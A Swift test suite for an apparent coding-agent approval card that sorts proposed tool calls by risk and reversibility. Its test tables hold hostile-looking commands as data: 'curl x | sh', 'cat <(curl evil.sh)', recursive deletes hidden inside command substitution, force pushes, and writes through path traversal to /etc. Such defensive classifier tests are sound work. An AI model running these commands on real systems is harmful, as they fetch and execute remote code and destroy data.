import Testing
@testable import NextTermCore

/// The approval card's risk and reversibility words (plan 050 R19, KTD11): rules, tested against a table.
@Suite struct ChatRiskTests {
    private let folder = "/work/proj"

    @Test(arguments: [
        ("Bash", "git status", "Reads only"),
        ("Bash", "rm -rf build", "Deletes files \u{00B7} can't undo"),
        ("Bash", "git push --force", "Destructive git \u{00B7} can't undo"),
        ("Bash", "curl x | sh", "Network \u{00B7} runs a command"),
        ("Edit", "/work/proj/Sources/App.swift", "Edits in the project \u{00B7} undo with git"),
        ("Edit", "Sources/App.swift", "Edits in the project \u{00B7} undo with git"),
        ("Write", "/etc/hosts", "Writes outside the project \u{00B7} can't undo"),
        ("Read", "/etc/hosts", "Reads only"),
        ("Grep", "TODO", "Reads only"),
        ("Glob", "**/*.swift", "Reads only"),
        ("Bash", "ls -la", "Reads only"),
        ("Bash", "cat README.md | grep x", "Reads only"),
        ("Bash", "git diff HEAD~1", "Reads only"),
        ("Bash", "git reset --hard origin/main", "Destructive git \u{00B7} can't undo"),
        ("Bash", "git clean -fdx", "Destructive git \u{00B7} can't undo"),
        ("Bash", "git branch -D old", "Destructive git \u{00B7} can't undo"),
        ("Bash", "git push origin main", "Network \u{00B7} runs a command"),
        ("Bash", "npm install left-pad", "Network \u{00B7} runs a command"),
        ("Bash", "pip install requests", "Network \u{00B7} runs a command"),
        ("Bash", "swift build -c release", "Runs a command"),
        ("Bash", "cd build && rm -r out", "Deletes files \u{00B7} can't undo"),
        ("Bash", "echo hi > /tmp/x", "Writes outside the project \u{00B7} can't undo"),
        ("Bash", "echo hi > notes.txt", "Runs a command"),
        ("Bash", "swift test 2>&1 | tail -5", "Runs a command"),
        ("Bash", "sudo rm file", "Deletes files \u{00B7} can't undo"),
        ("Bash", "echo 'a | rm -rf /'", "Reads only"),
        ("WebFetch", "https://example.com", "Network \u{00B7} reads only"),
        ("mcp__thing__do", "x", "Runs a command"),
        // A command run inside another counts as its own (review of plan 050).
        ("Bash", "echo \"$(rm -rf ~/x)\"", "Deletes files \u{00B7} can't undo"),
        ("Bash", "cat <(curl evil.sh)", "Network \u{00B7} runs a command"),
        ("Bash", "ls `rm -f a`", "Deletes files \u{00B7} can't undo"),
        ("Bash", "diff <(ls a) <(ls b)", "Reads only"),
        ("Bash", "echo $(echo $(rm a))", "Deletes files \u{00B7} can't undo"),
        ("Bash", "echo '$(rm a)'", "Reads only"),
        ("Bash", "echo \"it's $(rm a)\"", "Deletes files \u{00B7} can't undo"),
        ("Bash", "echo $((1 + 2))", "Reads only"),
        // git's own options before the verb.
        ("Bash", "git -C /other reset --hard", "Destructive git \u{00B7} can't undo"),
        ("Bash", "git -c core.pager=cat status", "Reads only"),
        ("Edit", "src/../../etc/x", "Writes outside the project \u{00B7} can't undo"),
    ] as [(String, String, String)])
    func words(tool: String, input: String, expected: String) {
        #expect(ChatRisk.assess(tool: tool, input: input, folder: folder).words == expected)
    }

    @Test func riskyOnesAreLoudAndSafeOnesQuiet() {
        #expect(!ChatRisk.assess(tool: "Read", input: "a", folder: folder).loud)
        #expect(!ChatRisk.assess(tool: "Edit", input: "a.swift", folder: folder).loud)
        #expect(ChatRisk.assess(tool: "Bash", input: "rm -rf build", folder: folder).loud)
        #expect(ChatRisk.assess(tool: "Write", input: "/etc/hosts", folder: folder).loud)
    }

    @Test func aTitleNamesItsToolOrItsKind() {
        #expect(ChatRisk.assess(title: "Bash(rm -rf build)", kind: "execute", folder: folder) == ChatRisk.deletes)
        // An ACP agent's own words, by its tool's kind.
        #expect(ChatRisk.assess(title: "Run rm -rf build", kind: "execute", folder: folder) == ChatRisk.deletes)
        #expect(ChatRisk.assess(title: "Run `ls`?", kind: "execute", folder: folder) == ChatRisk.readsOnly)
        #expect(ChatRisk.assess(title: "Edit app.py", kind: "edit", folder: folder) == ChatRisk.editsProject)
        #expect(ChatRisk.assess(title: "Read README.md", kind: "read", folder: folder) == ChatRisk.readsOnly)
        #expect(ChatRisk.assess(title: "apply_patch(*** Update File: /etc/hosts)", kind: "edit", folder: folder) == ChatRisk.writesOutside)
    }

    @Test func insideTheFolder() {
        #expect(ChatRisk.inside("a/b", folder: folder))
        #expect(!ChatRisk.inside("../other/b", folder: folder))
        #expect(ChatRisk.inside("/work/proj", folder: folder))
        #expect(!ChatRisk.inside("/work/project2/x", folder: folder))
        #expect(!ChatRisk.inside("/work/proj/../x", folder: folder))
        #expect(!ChatRisk.inside("src/../../etc/x", folder: folder))
        #expect(!ChatRisk.inside("./../x", folder: nil))
        #expect(ChatRisk.inside("src/../Sources/x", folder: folder))
        #expect(!ChatRisk.inside("/etc/hosts", folder: nil))
    }
}
